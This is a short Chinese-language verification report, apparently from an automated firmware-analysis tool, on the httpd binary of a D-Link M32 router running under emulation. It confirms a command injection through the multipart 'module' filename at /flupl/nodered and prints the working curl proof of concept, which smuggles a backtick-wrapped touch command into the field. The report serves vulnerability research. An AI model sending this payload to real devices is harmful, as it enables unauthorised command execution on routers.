# 动态验证（待人工复核）

- 目标：`/home/vboxuser/cross-fw/dlink-m32/rootfs/usr/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 4 · `sub_419930` → system[ci]

- 结论：**动态确认（命令执行）**
- 源：multipart_filename(filename) · via `(const char *)(a1 + 0x5D9)` · 端点 `/flupl/nodered`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `module` = `x.tar.gz'touch…（40B）` | 命令已执行 |  |

```
curl -sS -X POST "http://192.168.123.254:80/flupl/nodered" -H "Host: 192.168.123.254:80" -H "Content-Type: multipart/form-data; boundary=----mangoBoundary42" -H "Connection: close" --data "module=x.tar.gz%60touch%24%7BIFS%7Dm2227e78faa%60x.tar.gz"
```

